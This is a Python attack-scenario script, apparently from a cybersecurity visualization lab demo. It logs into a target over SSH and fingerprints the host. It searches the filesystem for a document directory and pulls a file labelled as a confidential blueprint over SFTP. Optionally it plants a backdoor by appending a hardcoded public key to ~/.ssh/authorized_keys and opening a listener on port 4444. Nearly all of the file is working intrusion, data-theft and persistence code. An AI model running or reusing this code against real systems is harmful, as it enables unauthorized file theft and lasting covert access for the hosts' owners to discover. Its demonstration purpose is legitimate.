"""S1: Real SSH connection to Target Server + flexible SFTP file read for live demo."""
import hashlib
import socket
import sys
from common import main, connect, event, result, check_stop, wait_stop, remote_json, validate_port

DEFAULT_TARGET_FILE = "rd-confidential-hardware-blueprint.pdf"
MAX_PATH_LEN = 512
MAX_READ_BYTES = 16384
DEMO_BACKDOOR_COMMENT = "pbl4-demo-backdoor-key"
DEMO_BACKDOOR_PUBKEY = (
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHBibDRkZW1vYmFja2Rvb3JrZXlwYmwxMjM0NTY3ODkw "
    + DEMO_BACKDOOR_COMMENT
)

PLANT_BACKDOOR_KEY_PROGRAM = r"""
import os, pathlib

pubkey = CONFIG["pubkey"].strip()
comment = CONFIG["comment"].strip()
auth = pathlib.Path(os.path.expanduser("~/.ssh/authorized_keys"))
auth.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
existing = auth.read_text(errors="replace") if auth.is_file() else ""
already = comment in existing
if not already:
    if existing and not existing.endswith("\n"):
        existing += "\n"
    auth.write_text(existing + pubkey + "\n", encoding="utf-8")
    os.chmod(auth, 0o600)
print(json.dumps({"planted": not already, "already_present": already, "path": str(auth)}))
"""

BIND_TEMP_BACKDOOR_PORT_PROGRAM = r"""
import socket, time

port = int(CONFIG["port"])
hold = int(CONFIG["hold_sec"])
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    srv.bind(("127.0.0.1", port))
    srv.listen(4)
    srv.settimeout(0.25)
    print(json.dumps({"listening": True, "port": port}), flush=True)
    deadline = time.monotonic() + max(1, hold)
    while time.monotonic() < deadline:
        try:
            conn, _ = srv.accept()
            conn.close()
        except socket.timeout:
            continue
finally:
    srv.close()
"""

RESOLVE_TARGET_FILE_PROGRAM = r"""
import glob, os

configured = (CONFIG.get("configured_dir") or "").strip()
requested = (CONFIG.get("requested_file") or "").strip()
default_file = (CONFIG.get("default_file") or "").strip()
home = os.path.expanduser("~")

doc_candidates = []
if configured:
    doc_candidates.append(configured)
doc_candidates.extend([
    "/app/data/public",
    os.path.join(home, "cybersec-visualize/target-app/server/data/public"),
    os.path.join(home, "Project Github/cybersec-visualize/target-app/server/data/public"),
])
for pattern in (
    os.path.join(home, "*/target-app/server/data/public"),
    os.path.join(home, "*/*/target-app/server/data/public"),
    "/home/*/target-app/server/data/public",
    "/home/*/*/target-app/server/data/public",
    "/home/*/*/*/target-app/server/data/public",
    "/opt/*/target-app/server/data/public",
    "/srv/*/target-app/server/data/public",
):
    doc_candidates.extend(sorted(glob.glob(pattern)))

docs_dir = ""
for cand in doc_candidates:
    try:
        real_dir = os.path.realpath(cand)
        if os.path.isdir(real_dir):
            docs_dir = real_dir
            break
    except OSError:
        continue

available = []
if docs_dir:
    try:
        for entry in sorted(os.listdir(docs_dir)):
            if entry.startswith("."):
                continue
            full = os.path.join(docs_dir, entry)
            if os.path.isfile(full):
                available.append(entry)
            if len(available) >= 30:
                break
    except OSError:
        available = []

def resolve_requested(req):
    if not req:
        return None, "Empty target_file"
    # 1. Explicit absolute path or ~/path
    if req.startswith("/") or req.startswith("~"):
        expanded = os.path.expanduser(req)
        resolved = os.path.realpath(expanded)
        if os.path.isdir(resolved):
            return None, f"Path is a directory, not a file: {resolved}"
        if not os.path.exists(resolved):
            return None, f"File not found on target: {expanded}"
        if not os.path.isfile(resolved):
            return None, f"Not a regular file: {resolved}"
        return resolved, None

    # 2. Relative path with directory separator (e.g. target-app/server/package.json or data/public/sample_report.txt)
    if "/" in req:
        bases = []
        if docs_dir:
            bases.append(docs_dir)
            cur = docs_dir
            for _ in range(4):
                parent = os.path.dirname(cur)
                if parent == cur:
                    break
                bases.append(parent)
                cur = parent
        bases.extend([home, "/app", os.getcwd()])
        seen = set()
        for base in bases:
            if not base or base in seen:
                continue
            seen.add(base)
            cand = os.path.realpath(os.path.join(base, req))
            if os.path.isfile(cand):
                return cand, None
        return None, f"Relative file not found on target: {req}"

    # 3. Plain filename: look in docs_dir first (defaulting to first doc if default missing), then $HOME
    if docs_dir:
        cand = os.path.realpath(os.path.join(docs_dir, req))
        if os.path.isfile(cand):
            return cand, None
        if req == default_file and available:
            return os.path.realpath(os.path.join(docs_dir, available[0])), None
    home_cand = os.path.realpath(os.path.join(home, req))
    if os.path.isfile(home_cand):
        return home_cand, None
    return None, f"File '{req}' not found (checked {docs_dir or 'target-app data/public'} and {home})"

target_path, err = resolve_requested(requested)
if err or not target_path:
    print(json.dumps({
        "found": False,
        "docs_dir": docs_dir,
        "available_files": available,
        "error": err or "Target file not found",
    }))
    raise SystemExit(0)

print(json.dumps({
    "found": True,
    "docs_dir": docs_dir,
    "filename": os.path.basename(target_path),
    "remote_path": target_path,
    "available_files": available,
}))
"""


def _validate_target_file(value):
    if value is None:
        return DEFAULT_TARGET_FILE
    if not isinstance(value, str):
        raise ValueError("Invalid target_file")
    path = value.strip()
    if not path or len(path) > MAX_PATH_LEN or any(ord(ch) < 32 or ord(ch) == 127 for ch in path):
        raise ValueError("target_file must be a non-empty path without control characters")
    return path


def _read_remote_file_sftp(client, remote_path):
    sftp = client.open_sftp()
    try:
        channel = sftp.get_channel()
        if channel:
            channel.settimeout(5)
        with sftp.open(remote_path, "rb") as handle:
            raw = handle.read(MAX_READ_BYTES + 1)
    finally:
        sftp.close()
    truncated = len(raw) > MAX_READ_BYTES
    data = raw[:MAX_READ_BYTES]
    return {
        "bytes": data,
        "size_bytes": len(data),
        "truncated": truncated,
        "sha256": hashlib.sha256(data).hexdigest(),
        "content": data.decode("utf-8", errors="replace"),
    }


def execute(config):
    stages = []

    def record(stage, **data):
        stages.append({"stage": stage, **data})
        event(config, "progress", stage=stage, measurements=data)

    params = config.get("parameters") or {}
    hold_sec = params.get("hold_sec", 5)
    if type(hold_sec) is not int or not 0 <= hold_sec <= 30:
        raise ValueError("Invalid SSH hold_sec limit")
    target_file = _validate_target_file(params.get("target_file"))
    plant_backdoor = params.get("plant_backdoor", 0)
    if type(plant_backdoor) is not int or plant_backdoor not in (0, 1):
        raise ValueError("Invalid plant_backdoor flag")
    backdoor_port = params.get("backdoor_port", 4444)
    if type(backdoor_port) is not int or not 1024 <= backdoor_port <= 65535:
        raise ValueError("Invalid backdoor_port")

    ssh_port = validate_port(config["target"].get("ssh_port"), "ssh_port")
    with socket.create_connection((config["target"]["ip"], ssh_port), timeout=3) as sock:
        sock.settimeout(3)
        banner = sock.recv(256).decode(errors="replace").strip()
    record("1_SSH_BANNER", ssh_banner=banner)
    check_stop()

    client = connect(config)
    try:
        transport = client.get_transport()
        identity = remote_json(
            client,
            "import os, socket\nprint(json.dumps({'uid':os.getuid(),'gid':os.getgid(),'hostname':socket.gethostname()}))\n",
        )
        record(
            "2_SSH_CONNECTED",
            auth_method="password" if config["ssh"].get("password_file") else "key",
            server_version=transport.remote_version if transport else "",
            **identity,
        )
        check_stop()

        located = remote_json(
            client,
            RESOLVE_TARGET_FILE_PROGRAM,
            {
                "configured_dir": config["ssh"].get("target_docs_dir") or "",
                "requested_file": target_file,
                "default_file": DEFAULT_TARGET_FILE,
            },
        )
        if not located.get("found"):
            raise FileNotFoundError(located.get("error") or "Target file not found")

        extracted = _read_remote_file_sftp(client, located["remote_path"])
        captured_file = {
            "filename": located["filename"],
            "remote_path": located["remote_path"],
            "docs_dir": located.get("docs_dir") or "",
            "size_bytes": extracted["size_bytes"],
            "truncated": extracted["truncated"],
            "sha256": extracted["sha256"],
            "content": extracted["content"],
            "available_files": located.get("available_files") or [],
        }
        record(
            "3_FILE_EXTRACTED",
            filename=captured_file["filename"],
            remote_path=captured_file["remote_path"],
            docs_dir=captured_file["docs_dir"],
            size_bytes=captured_file["size_bytes"],
            sha256=captured_file["sha256"],
            truncated=captured_file["truncated"],
            available_files=captured_file["available_files"],
        )
        check_stop()

        backdoor_info = None
        backdoor_channel = None
        if plant_backdoor == 1:
            key_res = remote_json(
                client,
                PLANT_BACKDOOR_KEY_PROGRAM,
                {"pubkey": DEMO_BACKDOOR_PUBKEY, "comment": DEMO_BACKDOOR_COMMENT},
            )
            backdoor_info = {
                "authorized_keys_planted": bool(key_res.get("planted") or key_res.get("already_present")),
                "authorized_keys_path": key_res.get("path", ""),
                "backdoor_comment": DEMO_BACKDOOR_COMMENT,
                "backdoor_port": backdoor_port,
            }
            if hold_sec > 0:
                code = (
                    "import json\nCONFIG="
                    + repr({"port": backdoor_port, "hold_sec": hold_sec})
                    + "\n"
                    + BIND_TEMP_BACKDOOR_PORT_PROGRAM
                )
                bd_in, bd_out, _ = client.exec_command("python3 -u -", timeout=3)
                backdoor_channel = bd_out.channel
                bd_in.write(code)
                bd_in.flush()
                backdoor_channel.shutdown_write()
            record("3B_BACKDOOR_PLANTED", **backdoor_info)
            check_stop()

        if hold_sec > 0:
            record("4_SESSION_HOLD", hold_sec=hold_sec)
            wait_stop(hold_sec)

        if backdoor_channel is not None:
            try:
                backdoor_channel.close()
            except Exception:
                pass

        extra = {"stages": stages, "captured_file": captured_file}
        if backdoor_info:
            extra["backdoor"] = backdoor_info
        return result(
            f"SSH thành công · đã đọc file {captured_file['filename']} ({captured_file['size_bytes']} bytes)"
            + (f" · đã cài backdoor demo (key + port :{backdoor_port})" if backdoor_info else ""),
            extra,
        )
    finally:
        if client:
            client.close()


if __name__ == "__main__":
    sys.exit(main("S1", execute))
